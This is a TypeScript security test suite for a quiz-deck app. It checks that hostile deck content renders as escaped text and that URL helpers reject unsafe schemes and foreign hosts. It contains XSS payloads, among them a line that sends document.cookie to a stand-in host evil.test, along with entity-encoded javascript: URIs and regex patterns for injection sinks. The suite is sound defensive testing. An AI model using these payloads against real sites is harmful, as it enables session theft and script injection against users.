/**
 * Milestone 4 Pre-BYO Gate (Opus Round 4):
 * "A malicious community deck is the likeliest key thief. Render every deck
 * field as text, never HTML. Ship BYO last, after testing deck rendering against XSS."
 *
 * This suite combines:
 *   1. Static source audit across ALL `src/**\/*.{ts,tsx}` banning HTML/script injection sinks.
 *   2. Runtime React SSR rendering (`renderToStaticMarkup`) of `FormatCodeText` and
 *      `QuestionCard` (pre-submit + post-submit) fed hostile payloads in EVERY deck field.
 *   3. Runtime export & URL helper checks (`studyExports`, `shareCard`, `deckPack`,
 *      `poolQuality`, `communityUrl`).
 */
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import test from 'node:test';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';

import { QuestionCard } from '../src/components/QuestionCard';
import { createInitialProgress } from '../src/engine/eloEngine';
import { computeExamReadinessPrediction } from '../src/engine/psychometrics';
import { buildDeckPackV1 } from '../src/engine/deckPack';
import { emptyMistakeStore } from '../src/engine/mistakeNotebook';
import { parseQuestionsJson } from '../src/engine/poolParser';
import type { PoolQuestion, RenderedQuestion, SubmissionFeedback } from '../src/types/quiz';
import {
  buildSameOriginPoolShareUrl,
  resolveSameOriginPoolUrl,
} from '../src/utils/communityUrl';
import { FormatCodeText } from '../src/utils/formatCodeText';
import { buildPoolQualityReportUrl, analyzePoolQuestions } from '../src/utils/poolQuality';
import { buildAbilityCardSvg } from '../src/utils/shareCard';
import { buildAnkiTsv, buildPrintableCheatSheetHtml } from '../src/utils/studyExports';

function walkSrcFiles(dir: string): string[] {
  const out: string[] = [];
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    const full = join(dir, entry.name);
    if (entry.isDirectory()) {
      out.push(...walkSrcFiles(full));
    } else if (entry.isFile() && /\.(ts|tsx)$/.test(entry.name)) {
      out.push(full);
    }
  }
  return out;
}

const HOSTILE_PAYLOADS = [
  '<script>window.__xss=1</script>',
  '<img src=x onerror=alert(1)>',
  '"><svg/onload=fetch("https://evil.test/?k="+document.cookie)>',
  'javascript:alert(1)',
  '</pre><script>alert(2)</script>',
  '<iframe src="javascript:alert(3)"></iframe>',
];

const FORBIDDEN_HTML_TAGS = new Set([
  'script',
  'iframe',
  'object',
  'embed',
  'img',
  'base',
  'foreignobject',
  'animate',
  'set',
  'use',
  'math',
]);

const URI_ATTRIBUTES = new Set(['href', 'src', 'xlink:href', 'action', 'formaction', 'poster', 'data']);

interface ParsedHtmlTag {
  readonly name: string;
  readonly attrs: ReadonlyArray<{ readonly name: string; readonly value: string }>;
  readonly raw: string;
}

/** Decode HTML numeric & named entities relevant to URI scheme / attribute evasion. */
function decodeHtmlEntities(input: string): string {
  return input
    .replace(/&#x([0-9a-f]+);?/gi, (_, hex: string) => {
      const cp = Number.parseInt(hex, 16);
      return Number.isFinite(cp) && cp >= 0 && cp <= 0x10ffff ? String.fromCodePoint(cp) : '';
    })
    .replace(/&#([0-9]+);?/g, (_, dec: string) => {
      const cp = Number.parseInt(dec, 10);
      return Number.isFinite(cp) && cp >= 0 && cp <= 0x10ffff ? String.fromCodePoint(cp) : '';
    })
    .replace(/&colon;?/gi, ':')
    .replace(/&tab;?/gi, '\t')
    .replace(/&newline;?/gi, '\n')
    .replace(/&quot;/gi, '"')
    .replace(/&apos;/gi, "'")
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&amp;/gi, '&');
}

/**
 * State-machine HTML/SVG opening-tag tokenizer (B-16).
 * Properly handles `/` as an attribute separator (catching `<svg/onload=...>`, `<img/onerror=...>`)
 * as well as quoted/unquoted attribute values so regex blind spots cannot slip through.
 */
function tokenizeOpeningHtmlTags(markup: string): ParsedHtmlTag[] {
  const tags: ParsedHtmlTag[] = [];
  const len = markup.length;
  let i = 0;

  while (i < len) {
    const open = markup.indexOf('<', i);
    if (open === -1) break;

    // Skip HTML comments <!-- ... -->
    if (markup.startsWith('<!--', open)) {
      const endComment = markup.indexOf('-->', open + 4);
      i = endComment === -1 ? len : endComment + 3;
      continue;
    }

    // Skip closing tags </...> and doctypes/processing instructions <!...> / <?...>
    const nextCh = markup[open + 1];
    if (!nextCh || !/[A-Za-z]/.test(nextCh)) {
      i = open + 1;
      continue;
    }

    // Read tag name
    let p = open + 1;
    while (p < len && /[A-Za-z0-9:-]/.test(markup[p])) p += 1;
    const tagName = markup.slice(open + 1, p).toLowerCase();

    const attrs: Array<{ name: string; value: string }> = [];
    while (p < len) {
      // Both whitespace and `/` separate attributes in HTML5 (e.g. `<svg/onload=1>`)
      while (p < len && /[\s/]/.test(markup[p])) p += 1;
      if (p >= len || markup[p] === '>') {
        if (p < len) p += 1;
        break;
      }

      // Read attribute name
      const nameStart = p;
      while (p < len && !/[\s=/>"']/.test(markup[p])) p += 1;
      const attrName = markup.slice(nameStart, p).toLowerCase();
      if (!attrName) {
        p += 1;
        continue;
      }

      while (p < len && /\s/.test(markup[p])) p += 1;
      let attrValue = '';
      if (p < len && markup[p] === '=') {
        p += 1;
        while (p < len && /\s/.test(markup[p])) p += 1;
        if (p < len && (markup[p] === '"' || markup[p] === "'")) {
          const quote = markup[p];
          p += 1;
          const valStart = p;
          while (p < len && markup[p] !== quote) p += 1;
          attrValue = markup.slice(valStart, p);
          if (p < len && markup[p] === quote) p += 1;
        } else {
          const valStart = p;
          while (p < len && !/[\s>]/.test(markup[p])) p += 1;
          attrValue = markup.slice(valStart, p);
        }
      }
      attrs.push({ name: attrName, value: attrValue });
    }

    tags.push({ name: tagName, attrs, raw: markup.slice(open, p) });
    i = p;
  }

  return tags;
}

function assertNoRawHtmlInjection(
  markup: string,
  context: string,
  opts: { readonly allowSafeSvg?: boolean; readonly allowStaticPrintButton?: boolean } = {}
): void {
  const tags = tokenizeOpeningHtmlTags(markup);
  for (const tag of tags) {
    assert.equal(
      FORBIDDEN_HTML_TAGS.has(tag.name),
      false,
      `${context}: forbidden <${tag.name}> tag found in ${tag.raw}`
    );
    if (tag.name === 'svg' && !opts.allowSafeSvg) {
      assert.fail(`${context}: unexpected <svg> tag found in ${tag.raw}`);
    }
    if (tag.name === 'meta') {
      const httpEquiv = tag.attrs.find((a) => a.name === 'http-equiv')?.value.toLowerCase();
      assert.notEqual(httpEquiv, 'refresh', `${context}: meta refresh tag forbidden`);
    }

    for (const attr of tag.attrs) {
      if (attr.name === 'srcdoc') {
        assert.fail(`${context}: forbidden srcdoc attribute in ${tag.raw}`);
      }
      if (/^on[a-z]/.test(attr.name)) {
        const isAllowedPrintBtn =
          Boolean(opts.allowStaticPrintButton) &&
          tag.name === 'button' &&
          attr.name === 'onclick' &&
          attr.value.trim() === 'window.print()';
        assert.equal(
          isAllowedPrintBtn,
          true,
          `${context}: injected event handler attribute "${attr.name}" inside tag: ${tag.raw}`
        );
      }
      if (URI_ATTRIBUTES.has(attr.name)) {
        const normalizedUri = decodeHtmlEntities(attr.value)
          // Strip ASCII control chars & whitespace that browsers ignore inside URI schemes
          .replace(/[\u0000-\u0020]+/g, '')
          .toLowerCase();
        assert.equal(
          /^(?:javascript:|vbscript:|data:text\/html|data:image\/svg\+xml)/.test(normalizedUri),
          false,
          `${context}: unsafe URI "${attr.name}=${attr.value}" inside tag: ${tag.raw}`
        );
      }
    }
  }
}

test('XSS Audit 0 (B-16 negative self-test): assertNoRawHtmlInjection rejects every raw hostile payload including <svg/onload> and entity-encoded javascript:', () => {
  const mustThrowPayloads = [
    ...HOSTILE_PAYLOADS.filter((p) => p !== 'javascript:alert(1)'),
    '<svg/onload=alert(1)>',
    '<svg/onload="alert(1)">',
    '<a href="javascript:alert(1)">click</a>',
    '<a href="&#106;avascript:alert(1)">click</a>',
    '<a href="java&#x09;script:alert(1)">click</a>',
    '<div onclick=alert(1)>x</div>',
    '<object data="javascript:alert(1)"></object>',
    '<embed src="javascript:alert(1)">',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<svg><foreignObject><div>hi</div></foreignObject></svg>',
  ];
  for (const payload of mustThrowPayloads) {
    assert.throws(
      () => assertNoRawHtmlInjection(payload, 'negative-self-test'),
      `assertNoRawHtmlInjection MUST reject raw payload: ${payload}`
    );
  }
  // Even with allowSafeSvg:true, <svg/onload=...> MUST still be rejected!
  assert.throws(() =>
    assertNoRawHtmlInjection('<svg/onload=alert(1)>', 'negative-svg-onload', { allowSafeSvg: true })
  );
});

test('XSS Audit 1: static source scan finds zero HTML/JS injection sinks across src/ and index.html', () => {
  const srcRoot = new URL('../src', import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1');
  const indexHtmlPath = new URL('../index.html', import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1');
  const files = walkSrcFiles(srcRoot);
  assert.ok(files.length > 20, 'expected to scan src/ TypeScript files');

  const forbiddenPatterns: Array<{ name: string; re: RegExp }> = [
    { name: 'dangerouslySetInnerHTML', re: /\bdangerouslySetInnerHTML\b/ },
    { name: '.innerHTML', re: /\.innerHTML\b/ },
    { name: '["innerHTML"]', re: /\[\s*['"`]innerHTML['"`]\s*\]/ },
    { name: '.outerHTML', re: /\.outerHTML\b/ },
    { name: '["outerHTML"]', re: /\[\s*['"`]outerHTML['"`]\s*\]/ },
    { name: 'insertAdjacentHTML', re: /\binsertAdjacentHTML\b/ },
    { name: 'document.write/writeln', re: /\bdocument\.write(?:ln)?\b/ },
    { name: 'createContextualFragment', re: /\bcreateContextualFragment\b/ },
    { name: 'setHTMLUnsafe', re: /\bsetHTMLUnsafe\b/ },
    { name: 'srcDoc', re: /\bsrcDoc\b/i },
    { name: 'eval()', re: /\beval\s*\(/ },
    { name: 'new Function / Function()', re: /\b(?:new\s+)?Function\s*\(/ },
    { name: 'string setTimeout/setInterval', re: /\bset(?:Timeout|Interval)\s*\(\s*['"`]/ },
  ];

  const findings: string[] = [];
  for (const file of files) {
    const content = readFileSync(file, 'utf8');
    for (const { name, re } of forbiddenPatterns) {
      if (re.test(content)) {
        findings.push(`${file}: ${name}`);
      }
    }
  }
  assert.deepEqual(findings, [], `Forbidden XSS sink(s) detected: ${findings.join(', ')}`);

  // Audit root index.html: no inline scripts or inline on* handlers
  const rootIndex = readFileSync(indexHtmlPath, 'utf8');
  const indexTags = tokenizeOpeningHtmlTags(rootIndex);
  for (const tag of indexTags) {
    if (tag.name === 'script') {
      const hasSrc = tag.attrs.some((a) => a.name === 'src' && a.value.trim().length > 0);
      assert.equal(hasSrc, true, `index.html contains an inline <script> tag: ${tag.raw}`);
    }
    for (const attr of tag.attrs) {
      assert.equal(
        /^on[a-z]/.test(attr.name),
        false,
        `index.html contains inline event handler ${attr.name}: ${tag.raw}`
      );
    }
  }
});

test('XSS Audit 2: runtime React rendering of FormatCodeText and QuestionCard escapes every deck field', () => {
  const hostileQuestion: PoolQuestion = {
    id: 'xss-item-1',
    conceptId: 'xss-concept',
    topic: `Topic ${HOSTILE_PAYLOADS[0]}`,
    elo: 1300,
    isMultiSelect: false,
    question: `Stem with \`${HOSTILE_PAYLOADS[1]}\` and ${HOSTILE_PAYLOADS[0]}`,
    codeSnippet: `int main() { /* ${HOSTILE_PAYLOADS[4]} */ return 0; }`,
    options: [
      HOSTILE_PAYLOADS[0],
      HOSTILE_PAYLOADS[1],
      HOSTILE_PAYLOADS[2],
      HOSTILE_PAYLOADS[5],
    ],
    correctIndices: [0],
    explanation: `Expl ${HOSTILE_PAYLOADS[2]} and ${HOSTILE_PAYLOADS[1]}`,
    hint: `Hint ${HOSTILE_PAYLOADS[0]}`,
    optionExplanations: [
      `Opt0 ${HOSTILE_PAYLOADS[0]}`,
      `Opt1 ${HOSTILE_PAYLOADS[1]}`,
      `Opt2 ${HOSTILE_PAYLOADS[2]}`,
      `Opt3 ${HOSTILE_PAYLOADS[5]}`,
    ],
    glossary: {
      '<img src=x onerror=alert(1)>': HOSTILE_PAYLOADS[0],
      'regex(.*+?^${}()|[]\\)': HOSTILE_PAYLOADS[1],
      UB: HOSTILE_PAYLOADS[2],
    },
    mnemonic: `Memo ${HOSTILE_PAYLOADS[1]}`,
  };

  // Direct FormatCodeText SSR render (including hostile regex metacharacter glossary key)
  const formattedHtml = renderToStaticMarkup(
    React.createElement(FormatCodeText, {
      text: `${HOSTILE_PAYLOADS.join(' ')} \`${HOSTILE_PAYLOADS[1]}\` UB regex(.*+?^$\{}()|[]\\)`,
      glossary: hostileQuestion.glossary,
    })
  );
  assertNoRawHtmlInjection(formattedHtml, 'FormatCodeText');
  assert.ok(formattedHtml.includes('&lt;script&gt;'), 'payload should be escaped as visible text');
  assert.ok(formattedHtml.includes('&lt;svg/onload='), 'svg/onload payload should be escaped as visible text');

  const rendered: RenderedQuestion = {
    source: hostileQuestion,
    instanceKey: 'xss-inst-1',
    options: hostileQuestion.options,
    correctIndices: [0],
    optionExplanations: hostileQuestion.optionExplanations,
    optionOrder: [0, 1, 2, 3],
    isMultiSelect: false,
    deliveryMode: 'adaptive',
    retryId: null,
    selectionReason: HOSTILE_PAYLOADS[2],
    selectionReasonCode: 'zpd_match',
  };

  const feedback: SubmissionFeedback = {
    isCorrect: true,
    previousElo: 1200,
    newElo: 1220,
    eloDelta: 20,
    expectedScore: 0.5,
    retryScheduledIn: null,
  };

  // Pre-submit QuestionCard SSR render
  const preSubmitHtml = renderToStaticMarkup(
    React.createElement(QuestionCard, {
      rendered,
      questionNumber: 1,
      selectedIndices: [0],
      submitted: false,
      feedback: null,
      onSelectOption: () => {},
      onSubmit: () => {},
      onNext: () => {},
      onSkipFlag: () => {},
      lang: 'en',
      liveActiveSeconds: 12,
      onOptionHoverStart: () => {},
      onOptionHoverEnd: () => {},
      telemetry: null,
      onHintRevealed: () => {},
    })
  );
  assertNoRawHtmlInjection(preSubmitHtml, 'QuestionCard pre-submit', { allowSafeSvg: true });
  assert.ok(preSubmitHtml.includes('&lt;script&gt;window.__xss=1&lt;/script&gt;'));
  assert.ok(preSubmitHtml.includes('&lt;img src=x onerror=alert(1)&gt;'));
  assert.ok(preSubmitHtml.includes('&lt;svg/onload='));

  // Post-submit QuestionCard SSR render (exposes explanation, optionExplanations, glossary, mnemonic, redemption)
  const postSubmitHtml = renderToStaticMarkup(
    React.createElement(QuestionCard, {
      rendered,
      questionNumber: 1,
      selectedIndices: [0],
      submitted: true,
      feedback,
      onSelectOption: () => {},
      onSubmit: () => {},
      onNext: () => {},
      onSkipFlag: () => {},
      lang: 'en',
      liveActiveSeconds: 12,
      onOptionHoverStart: () => {},
      onOptionHoverEnd: () => {},
      telemetry: null,
      onHintRevealed: () => {},
      redemptionCallout: {
        priorMissedAtMs: Date.now() - 2 * 86_400_000,
        elapsed: { kind: 'days', count: 2 },
        wasConfidentlyWrong: false,
      },
    })
  );
  assertNoRawHtmlInjection(postSubmitHtml, 'QuestionCard post-submit', { allowSafeSvg: true });
  assert.ok(postSubmitHtml.includes('data-testid="post-answer-mnemonic"'));
  assert.ok(postSubmitHtml.includes('data-testid="redemption-callout"'));
  assert.ok(postSubmitHtml.includes('Memo '));
  assert.ok(postSubmitHtml.includes('&lt;img src=x onerror=alert(1)&gt;'));
  assert.ok(postSubmitHtml.includes('Expl '));
  assert.ok(postSubmitHtml.includes('Opt0 '));
  assert.ok(postSubmitHtml.includes('&lt;svg/onload='));
});

test('XSS Audit 3: exports, SVG share card, DeckPack attribution URLs, and community links neutralize hostile payloads', () => {
  const hostileQuestion: PoolQuestion = {
    id: 'xss-exp-1',
    conceptId: 'xss-exp',
    topic: HOSTILE_PAYLOADS[0],
    elo: 1200,
    isMultiSelect: false,
    question: HOSTILE_PAYLOADS[1],
    codeSnippet: HOSTILE_PAYLOADS[4],
    options: [
      HOSTILE_PAYLOADS[0],
      HOSTILE_PAYLOADS[1],
      HOSTILE_PAYLOADS[2],
      HOSTILE_PAYLOADS[5],
    ],
    correctIndices: [0],
    explanation: HOSTILE_PAYLOADS[2],
    hint: HOSTILE_PAYLOADS[5],
    mnemonic: HOSTILE_PAYLOADS[1],
  };

  // Printable cheat sheet HTML
  const cheatHtml = buildPrintableCheatSheetHtml({
    title: HOSTILE_PAYLOADS[0],
    pool: [hostileQuestion],
    progress: createInitialProgress([hostileQuestion.topic]),
    mistakeStore: emptyMistakeStore(),
    chapterNotes: {
      [HOSTILE_PAYLOADS[1]]: [HOSTILE_PAYLOADS[2], HOSTILE_PAYLOADS[0]],
    },
    lang: 'en',
  });
  assertNoRawHtmlInjection(cheatHtml, 'buildPrintableCheatSheetHtml', {
    allowStaticPrintButton: true,
  });
  assert.ok(cheatHtml.includes('&lt;script&gt;window.__xss=1&lt;/script&gt;'));

  // Anki TSV (neutralizes HTML tags + raw tabs/newlines)
  const tsv = buildAnkiTsv(
    [
      {
        ...hostileQuestion,
        question: `Line1\tCol2\n${HOSTILE_PAYLOADS[1]}`,
      },
    ],
    { lang: 'en', includeHint: true }
  );
  assertNoRawHtmlInjection(tsv, 'buildAnkiTsv');
  const tsvDataLine = tsv.split('\n').find((line) => !line.startsWith('#') && line.trim().length > 0);
  assert.ok(tsvDataLine, 'expected at least one Anki TSV data row');
  assert.equal(tsvDataLine.split('\t').length, 3, 'Anki TSV row must keep exactly 3 tab-separated columns');

  // SVG ability card
  const examNow = computeExamReadinessPrediction(
    [hostileQuestion],
    createInitialProgress([hostileQuestion.topic]),
    0
  );
  const svg = buildAbilityCardSvg({
    poolTitle: HOSTILE_PAYLOADS[2],
    examNow,
    chapters: [
      {
        topic: HOSTILE_PAYLOADS[0],
        totalQuestions: 2,
        seenQuestions: 2,
        totalConcepts: 1,
        seenConcepts: 1,
        masteredConcepts: 1,
        elo: 1300,
        masteryPct: 80,
        avgRetrievability: 0.9,
        minRetrievability: 0.9,
        needsStabilization: false,
        dueConceptCount: 0,
        tier: 'ready',
      },
    ],
    totalAnswered: 10,
    lang: 'en',
    shareUrl: `https://jayed.is-a.dev/elo-drill/${HOSTILE_PAYLOADS[2]}`,
  });
  assertNoRawHtmlInjection(svg, 'buildAbilityCardSvg', { allowSafeSvg: true });

  // DeckPack v1 strips javascript: / data: attribution URLs
  const hostilePackJson = JSON.stringify({
    format: 'elo-drill/deckpack',
    formatVersion: 1,
    deckId: '11111111-1111-4111-8111-111111111111',
    revision: 1,
    title: HOSTILE_PAYLOADS[0],
    languages: ['en'],
    shareable: true,
    license: 'CC-BY-4.0',
    attribution: [
      { name: 'Evil', url: 'javascript:alert(1)' },
      { name: 'DataUrl', url: 'data:text/html,<script>alert(1)</script>' },
      { name: 'Good', url: 'https://example.org/course' },
    ],
    origin: 'community',
    requires: [],
    ext: {},
    questions: [hostileQuestion],
  });
  const parsed = parseQuestionsJson(hostilePackJson);
  assert.equal(parsed.questions.length, 1);
  const attrs = parsed.deckPackMeta?.attribution ?? [];
  assert.equal(attrs[0]?.url, undefined, 'javascript: attribution URL must be stripped');
  assert.equal(attrs[1]?.url, undefined, 'data: attribution URL must be stripped');
  assert.equal(attrs[2]?.url, 'https://example.org/course');

  const rebuilt = buildDeckPackV1({
    title: HOSTILE_PAYLOADS[0],
    questions: [hostileQuestion],
    meta: { attribution: attrs, shareable: true, license: 'CC-BY-4.0', origin: 'community' },
  });
  assert.equal(rebuilt.attribution.every((a) => !a.url || /^https?:\/\//.test(a.url)), true);

  // Pool quality report link stays strictly on GitHub issues URL
  const reportUrl = buildPoolQualityReportUrl(
    HOSTILE_PAYLOADS[0],
    analyzePoolQuestions([hostileQuestion])
  );
  assert.ok(reportUrl.startsWith('https://github.com/Anas-Jayed/elo-drill/issues/new?'));
  assert.equal(reportUrl.includes('<script'), false);

  // Community pool URLs reject javascript:, data:, external hosts, backslash-relative, userinfo, port mismatch, and traversal
  assert.equal(resolveSameOriginPoolUrl('javascript:alert(1)', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('data:text/html,<h1>x</h1>', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('https://evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('//evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('/\\evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('https://jayed.is-a.dev@evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('http://jayed.is-a.dev:8080/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('../secret.json', '/'), null);
  assert.equal(buildSameOriginPoolShareUrl('../evil', 'https://jayed.is-a.dev/elo-drill/'), null);
  assert.equal(
    buildSameOriginPoolShareUrl('javascript:alert(1)', 'https://jayed.is-a.dev/elo-drill/'),
    null
  );
});
